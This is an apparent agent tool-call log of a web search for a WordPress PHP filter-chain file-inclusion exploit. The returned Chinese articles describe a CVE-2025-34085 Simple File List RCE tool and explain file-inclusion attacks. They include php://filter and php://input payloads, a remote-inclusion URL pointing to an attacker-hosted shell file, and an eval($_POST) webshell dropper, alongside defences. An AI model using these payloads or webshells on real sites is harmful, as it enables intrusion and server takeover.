# Tool Call Report: web_search

## Basic Info

- **Tool**: web_search
- **Task**: 1-11
- **Identifier**: search_wp654_php83_filter_chai
- **Call ID**: 3EMYxWAY8OMjHi5CYr95aOE557P

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
max_refined_size: 10240
max_results: 10
query: WordPress 6.5.4 PHP filter chain RCE file inclusion LFI unauthenticated CVE 2024 exploit
``````````

## Execution Result

(empty)

## STDOUT

``````````
## Web Search: WordPress 6.5.4 PHP filter chain RCE file inclusion LFI unauthenticated CVE 2024 exploit

Search completed, found **6** results.

## Search Result Snippets (6 results)

1. **【网络安全】文件包含漏洞:从LFI到RCE的完整攻击链**
   URL: https://blog.csdn.net/2301_76986690/article/details/159585469

2. **一文讲清 PHP 文件包含漏洞:从漏洞成因(函数缺陷)到利用工具,再到防御代码示例,收藏这一篇就够了!**
   URL: https://blog.csdn.net/Button12138/article/details/153785801

3. **WordPress Simple File List插件远程代码执行漏洞利用工具详解**
   URL: https://cloud.tencent.com/developer/article/2628008

4. **Web应用的“秘密通道”:深入解析文件包含漏洞与命令执行**
   URL: https://blog.csdn.net/hnytgl/article/details/152257050

5. **一文讲清PHP文件包含漏洞,原理、利用与防御,收藏这一篇就够了!**
   URL: https://blog.csdn.net/fly_enum/article/details/150221219

6. **PHP网站搭建文件包含漏洞:PHP如何防御本地与远程文件包含(LFI/RFI)攻击**
   URL: https://m.php.cn/faq/2511288.html


Fetching page content from **6** URLs (concurrency=5, timeout=10s)...

Page fetching complete: **3** succeeded, **3** failed/empty.
Starting AI content refinement...

AI refinement complete. Extracted **3** relevant fragments from 1 chunks.

# Web Search Results for: WordPress 6.5.4 PHP filter chain RCE file inclusion LFI unauthenticated CVE 2024 exploit

## Distilled Content (3 fragments from 6 search results)

### Fragment 1 (Score: 0.85, Lines 9-13)

=== [3] WordPress Simple File List插件远程代码执行漏洞利用工具详解 ===
URL: https://cloud.tencent.com/developer/article/2628008
Content:
[Page: WordPress Simple File List插件远程代码执行漏洞利用工具详解-腾讯云开发者社区-腾讯云]
WordPress Simple File List插件远程代码执行漏洞利用工具详解-腾讯云开发者社区-腾讯云 qife122 WordPress Simple File List插件远程代码执行漏洞利用工具详解 原创 关注作者 腾讯云 开发者社区 文档 建议反馈 控制台 登录/注册 首页 学习 活动 专区 圈层 工具 MCP广场 文章/答案/技术大牛 搜索 关闭 发布 qife122 社区首页 专栏 WordPress Simple File List插件远程代码执行漏洞利用工具详解 原创 qife122 关注 发布于 2026-02-05 16:47:43 232 举报 文章被收录于专栏： 网络安全技术点滴分享 WordPress Simple File List插件RCE利用工具 项目简介 本项目是一个针对CVE-2025-34085漏洞的专业级WordPress Simple File List插件远程代码执行（RCE）漏洞利用工具。该漏洞影响WordPress Simple File List插件4.2.3之前的所有版本，允许未经身份验证的攻击者上传恶意文件并执行任意系统命令，CVSS评分为10.0（严重级别）。 功能特性 多线程批量处理 ：支持最多20个并发线程，提高漏洞检测和利用效率 灵活的命令执行 ：支持自定义系统命令执行，可获取服务器敏感信息 自动URL规范化 ：智能处理目标URL格式，自动添加HTTP协议前缀 随机文件名生成 ：每次利用生成随机文件名，避免被安全设备检测 结果验证机制 ：支持通过预期子字符串验证命令执行结果 彩色输出界面 ：使用Colorama库提供直观的彩色终端输出 安装指南 系统要求 Python 3.6或更高版本 支持的操作系统：Windows/Linux/macOS 依赖安装 代码语言： bash 复制 pip install requests colorama 快速开始 克隆或下载项目文件 安装必要的Python依赖包 确保目标服务器运行易受攻击的WordPress Simple File List插件版本（<4.2.3） 使用说明 基本用法 代码语言： bash 复制 python3 CVE-2025-34085.py -u https://target.com/ --cmd "id" 参数说明 -u, --url ：目标WordPress网站URL --cmd ：要执行的系统命令（默认为"id"） 配置选项 可在脚本中修改以下配置参数： 代码语言： python 复制 EXPECTED_SUBSTRING = None  # 命令输出验证字符串 THREADS = 20              # 并发线程数 COMMAND = "id"            # 默认执行的系统命令 典型使用场景 安全评估 ：验证WordPress网站是否受CVE-2025-34085漏洞影响 渗透测试 ：在授权范围内测试目标系统的安全性 应急响应 ：快速检测组织内受影响的WordPress站点 核心代码 主程序结构 代码语言： python 复制 #!/usr/bin/env python3 from urllib.parse import urljoin from concurrent.futures import ThreadPoolExecutor from colorama import Fore, Style, init # 初始化彩色输出 init(autoreset=True) # 全局配置 EXPECTED_SUBSTRING = None  # 接受任何输出 THREADS = 20 "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "Accept": "*/*" UPLOAD_PATH = "/wp-content/plugins/simple-file-list/ee-upload-engine.php" RENAME_PATH = "/wp-content/plugins/simple-file-list/ee-file-engine.php" SHELL_PATH = "/wp-content/uploads/simple-file-list/" URL规范化函数 代码语言： python 复制 def normalize_url(domain): """ 规范化目标URL，确保包含协议前缀 Args: domain: 目标域名或URL Returns: 规范化后的完整URL """ if not domain.startswith("http://") and not domain.startswith("https://"): 随机字符串生成器 代码语言： python 复制 def rand_str(n=8): """ 生成指定长度的随机字符串 Args: n: 字符串长度，默认为8 Returns: 由小写字母和数字组成的随机字符串 """ Payload生成函数 代码语言： python 复制 def generate_payload(cmd=None, inline=False): """ 生成PHP代码payload Args: cmd: 要执行的系统命令 inline: 是否生成内联命令格式 Returns: PHP代码字符串 """ if inline: 漏洞利用主函数 代码语言： python 复制 def send_exploit(target): """ 发送漏洞利用请求到目标 Args: target: 目标URL Returns: 利用结果状态和信息 """ url = normalize_url(target) filename = rand_str() timestamp = str(int(time.time())) token = hashlib.md5(f'unique_salt{timestamp}'.encode()).hexdigest() # 生成包含PHP代码的payload php_payload = f"<?php\n{generate_payload()}\n?>" # 这里省略了具体的HTTP请求代码 # 实际实现包括文件上传、重命名和命令执行三个步骤 横幅显示函数 代码语言： python 复制 def banner(): """ 显示工具横幅和基本信息 使用红色加粗字体突出显示关键信息 """ print(Fore.RED + Style.BRIGHT + r""" ██████╗  ██╗       █████╗   ██████╗ ██╗  ██╗  █████╗  ███████╗ ██╗  ██╗ ██╔══██╗ ██║      ██╔══██╗ ██╔════╝ ██║ ██╔╝ ██╔══██╗ ██╔════╝ ██║  ██║ ██████╔╝ ██║      ███████║ ██║      █████╔╝  ███████║ ███████╗ ███████║ ██╔══██╗ ██║      ██╔══██║ ██║      ██╔═██╗  ██╔══██║ ╚════██║ ██╔══██║ ██████╔╝ ███████╗ ██║  ██║ ╚██████╗ ██║  ██╗ ██║  ██║ ███████║ ██║  ██║ ╚═════╝  ╚══════╝ ╚═╝  ╚═╝  ╚═════╝ ╚═╝  ╚═╝ ╚═╝  ╚═╝ ╚══════╝ ╚═╝  ╚═╝ CVE-2025-34085 — Simple File List WordPress Plugin RCE 📌 Author: Black Ash | B1ack4sh """) print(Fore.RED + "[•] Starting multithreaded exploit...\n") 漏洞背景 漏洞描述 Simple File List插件存在文件上传后重命名时的验证缺陷，攻击者可以： 上传包含PHP代码的伪图像文件（如.png） 通过易受攻击的脚本将文件重命名为.php扩展名 远程执行该文件，获得服务器的完整代码执行权限 影响版本 所有4.2.3之前的Simple File List插件版本 无需身份验证即可利用 公开的PoC和利用脚本已广泛传播 缓解措施 将Simple File List插件更新至4.2.3或更高版本 暂时禁用或删除插件 阻止对 ee-upload-engine.php ee-file-engine.php 脚本的访问 使用Web应用程序防火墙（WAF）监控和阻止恶意请求 注意事项 本工具仅供授权测试和教育研究使用 未经授权的系统访问是非法的 使用前请确保获得目标系统的明确授权 漏洞详情已分配CVE编号：CVE-2025-34085 该漏洞已被确认为CVE-2020-36847的重复项，但实际影响仍然存在FINISHED 6HFtX5dABrKlqXeO5PUv/84SoIo+TE3firf/5vX8AZ5YxIveGW9t/6b4OXfSIsBD 原创声明：本文系作者授权腾讯云开发者社区发表，未经许可，不得转载。 如有侵权，请联系 cloudcommunity@tencent.com 删除。 计算机 网络安全 原创声明：本文系作者授权腾讯云开发者社区发表，未经许可，不得转载。 如有侵权，请联系 cloudcommunity@tencent.com 删除。 计算机 网络安全 #人工智能 #AIGC #OpenAI #程序那些事 评论 登录 后参与评论 0 条评论 热度 最新 登录 后参与评论 推荐阅读

### Fragment 2 (Score: 0.75, Lines 26-29)

URL: https://blog.csdn.net/fly_enum/article/details/150221219
Content:
[Page: 一文讲清PHP文件包含漏洞，原理、利用与防御，收藏这一篇就够了！_php 文件包含漏洞-CSDN博客]
一文讲清PHP文件包含漏洞，原理、利用与防御，收藏这一篇就够了！_php 文件包含漏洞-CSDN博客 一文讲清PHP文件包含漏洞，原理、利用与防御，收藏这一篇就够了！ 最新推荐文章于 2026-04-05 21:38:50 发布 原创 最新推荐文章于 2026-04-05 21:38:50 发布 1k 阅读 19 28 CC 4.0 BY-SA版权 版权声明：本文为博主原创文章，遵循 CC 4.0 BY-SA 版权协议，转载请附上原文出处链接和本声明。 文章标签： #php #安全 #网络安全 #计算机 什么是文件包含漏洞？ 文件包含漏洞是PHP应用程序中常见的安全问题，当开发者使用包含函数引入文件时，如果传入的文件名参数未经严格校验，攻击者就可能利用这个漏洞读取敏感文件甚至执行恶意代码。 危险函数 PHP中有四个主要的文件包含函数： include() include_once() 这些函数在设计上允许动态包含文件，但如果不当使用就会成为安全漏洞的源头。 文件包含漏洞类型 本地文件包含(LFI - Local File Inclusion) 攻击者能够包含并执行服务器本地的文件。 利用方式： 直接读取Flag文件 通过PHP伪协议读取源代码 写入PHP木马获取webshell 示例1：基础LFI <?php ?> 利用方法： http://www.example.com/demo1.php?file=flag.php%00 这里使用了空字节截断技巧( %00 )，使得 .php 后缀被忽略，实际包含的是 flag.php 文件。 PHP伪协议利用 PHP提供了多种伪协议，可以用于文件包含攻击： 1. file:// 协议 访问本地文件系统： http://www.example.com/index.php?file=file://D:/phpStudy/WWW/flag.txt 2. php://filter 读取文件源代码（常用Base64编码避免直接执行）： http://4.chinalover.sinaapp.com/web7/index.php?file=php://filter/read=convert.base64-encode/resource=index.php 3. php://input 将POST数据作为PHP代码执行（需 allow_url_include=On ）： POST /index.php?file=php://input HTTP/1.1 <?php system('id'); ?> 远程文件包含(RFI - Remote File Inclusion) 攻击者可以包含远程服务器上的恶意文件。 必要条件： allow_url_fopen = On allow_url_include = On 示例2：基础RFI <?php ?> 利用方法： http://www.example.com/demo4.php?param=http://www.xx.com/attacker/PHPshell.txt? 问号后面的内容会被解释为查询字符串，从而截断原本要添加的后缀。 高级利用技巧 1. 日志文件污染 通过包含Apache或SSH日志文件，在其中注入PHP代码并执行。 2. Session文件包含 利用PHP session文件存储可控内容，然后包含session文件。 3. /proc/self/environ利用 在特定环境下，可以通过包含这个文件执行代码。 防御措施 白名单验证 ：只允许包含预定义的文件 禁用危险配置 ：``` allow_url_fopen = Off allow_url_include = Off 路径限制 ：设置 open_basedir 限制文件访问范围 输入过滤 ：严格校验用户输入的文件名参数 避免动态包含 ：尽可能使用静态文件包含 实战案例 案例1：CTF题目解析 题目URL： http://level3.tasteless.eu/index.php?file= 源码： <?php /*view file: php.ini hint enough, might just take you seconds to do?! */ include('anti_rfi.php'); //rfi is forbidden!!! ?> 解题步骤： 查看 php.ini 确认配置 使用 php://filter 读取源代码 分析源代码寻找flag 案例2：Webshell获取 准备木马文件 shell.php <?php fputs(fopen("shell.php", "w"), '<?php eval($_POST["xxx"])?>')?> 通过文件包含漏洞上传并执行 使用中国菜刀等工具连接webshell 网络安全学习路线&学习资源 下面给大家总结了一套适用于网安零基础的学习路线，应届生和转行人员都适用，学完保底6k！就算你底子差，如果能趁着网安良好的发展势头不断学习，日后跳槽大厂、拿到百万年薪也不是不可能！ 需要高清完整学习路线图，和全套网络安全技术教程的小伙伴！ ↓↓↓ 扫描下方图片即可前往获取↓↓↓ 学习资料电子文档 压箱底的好资料，全面地介绍网络安全的基础理论，包括逆向、八层网络防御、汇编语言、白帽子web安全、密码学、网络安全协议等，将基础理论和主流工具的应用实践紧密结合，有利于读者理解各种主流工具背后的实现机制。 网络安全源码合集+工具包 ​​​​​​ 视频教程 很多朋友都不喜欢晦涩的文字，我也为大家准备了视频教程，，每个章节都是当前板块的精华浓缩。 （全套教程点击领取哈） ​ CSDN大礼包：《黑客&网络安全入门&进阶学习资源包》免费分享 ​​ 因篇幅有限，仅展示部分资料，需要扫描下方图片即可前往获取 好了就写到这了,大家有任何问题也可以随时私信问我!希望大家不要忘记点赞收藏哦! 特别声明： 此教程为纯技术分享！本文的目的决不是为那些怀有不良动机的人提供及技术支持！也不承担因为技术被滥用所产生的连带责任！本书的目的在于最大限度地唤醒大家对网络安全的重视，并采取相应的安全措施，从而减少由网络安全而带来的经济损失。！！！ 确定要放弃本次机会？ 福利倒计时 立减 ¥ 普通VIP年卡可用 立即使用 程序媛西米 关注 19 点赞 28 收藏 觉得还不错? 一键收藏 知道了 评论 分享 复制链接 分享到 QQ 分享到新浪微博 扫一扫 举报 PHP 文件包含 漏洞 总结 坚持硬核 10-07 3991 首先，我们学习两个函数：require(string) include(string)这两个函数的作用是相同的， 就是将一个文件的内容包含在其所在的 php 代码中。 例如：我们写了一个1.txt文件放在服务器上，其内容为：<? php info()?> 当我们去请求这个页面的时候，自然而然，页面会原封不动的将这句话显示出来，那么有什么骚姿势可以让这句话作为 php 代码被解析呢？ 嘿... 参与评论 您还未登录，请先 登录 后发表或查看评论 文件包含 漏洞 qq_52016943的博客 08-17 2813 文件包含 漏洞 PHP 文件包含 漏洞 原理 利用 最新发布 2603_95102078的博客 04-05 404 PHP 文件包含 漏洞 是一种常见的 安全 问题。由于开发者未对可控 文件包含 函数进行严格过滤，允许攻击构造恶意路径/URL,将本地或远程的恶意文件加载到服务器端执行，导致敏感信息读取和远程代码执行。本地 文件包含 （Local File Inclusion，LFI）是指攻击者通过构造恶意路径，诱使应用加载并执行目标服务器本地系统中的文件，而非远程文件。远程 文件包含 （Remote File Inclusion，RFI）是指攻击者通过构造远程服务器上的文件 URL，诱使目标应用加载并执行远程服务器上的恶意文件。 PHP 漏洞 文件包含 漏洞 dogeace的博客 11-28 2029 php 语言中存在着下面几个函数存在 文件包含 的的功能，这些函数的本意是方便开发者及用户实现某些功能，但是如果不对 文件包含 的内容进行严格的的限定，会被攻击者恶意 利用 。这就是 php 文件包含 漏洞 。下面有四个函数可以实现 文件包含 分别是： 1.include（）；用此函数包含的时候，如果出现错误，会提出警告，跳过此步骤继续执行剩下的代码。 2.require（）；此函数 文件包含 出现错误的时候，终止程序的运行， include（）区别就是这里。 3.include_once() 1的唯一区别是文件只被包含一次，避免文 PHP 代码审计6— 文件包含 漏洞 W0ngk，一个安全菜鸡，一直在模仿，尚未有超越。 07-27 2321 文件包含 漏洞 整理 历史 漏洞 分析 文件包含 漏洞 全面详解 热门推荐 m0_46467017的博客 08-17 9万+ 1. 文件包含 漏洞 概述和SQL注入等攻击方式一样， 文件包含 漏洞 也是一种注入型 漏洞 ，其本质就是输入一段用户能 控制的脚本或者代码，并让服务端执行。什么叫包含呢？以 PHP 为例，我们常常把可重复使用的函数写入到单个文件中，在使用该函数时，直接调用此文件，而无需再次编写函数，这一过程叫做包含。有时候由于网站功能需求，会让前端用户选择要包含的文件，而开发人员又没有对要包含的文件进行 安全 考虑，就导致攻击者可以通过修改文件的位置来让后台执行任意文件，从而导致 文件包含 漏洞 。以 PHP 为例,常用的 文件包含 函数有以下四种。... 渗透测试学习篇（ 文件包含 漏洞 m0_59518755的博客 12-31 1491 小白学习渗透之 文件包含 防御 以及绕过。把可重复使用的函数写入单个文件中，在使用该函

### Fragment 3 (Score: 0.45, Lines 1-5)

=== [4] Web应用的“秘密通道”:深入解析文件包含漏洞与命令执行 ===
URL: https://blog.csdn.net/hnytgl/article/details/152257050
(fetch failed: all tls strategy failed: TLS Connection Failed(blog.csdn.net:443): Connection Reset | Raw Error: read tcp 192.168.107.77:41844->220.185.184.26:443: read: connection reset by peer | Config: proxy=none
TLS连接失败(blog.csdn.net:443): 连接被重置(可能被防火墙或安全设备拦截) | 原始错误: read tcp 192.168.107.77:41844->220.185.184.26:443: read: connection reset by peer | 调试配置: proxy=none
建议: 1.尝试开启「随机TLS指纹」绕过检测 2.检查是否被WAF拦截 3.尝试使用代理)


## Search Result Snippets (6 results)

1. **【网络安全】文件包含漏洞:从LFI到RCE的完整攻击链**
   URL: https://blog.csdn.net/2301_76986690/article/details/159585469

2. **一文讲清 PHP 文件包含漏洞:从漏洞成因(函数缺陷)到利用工具,再到防御代码示例,收藏这一篇就够了!**
   URL: https://blog.csdn.net/Button12138/article/details/153785801

3. **WordPress Simple File List插件远程代码执行漏洞利用工具详解**
   URL: https://cloud.tencent.com/developer/article/2628008

4. **Web应用的“秘密通道”:深入解析文件包含漏洞与命令执行**
   URL: https://blog.csdn.net/hnytgl/article/details/152257050

5. **一文讲清PHP文件包含漏洞,原理、利用与防御,收藏这一篇就够了!**
   URL: https://blog.csdn.net/fly_enum/article/details/150221219

6. **PHP网站搭建文件包含漏洞:PHP如何防御本地与远程文件包含(LFI/RFI)攻击**
   URL: https://m.php.cn/faq/2511288.html


``````````

## STDERR

(empty)
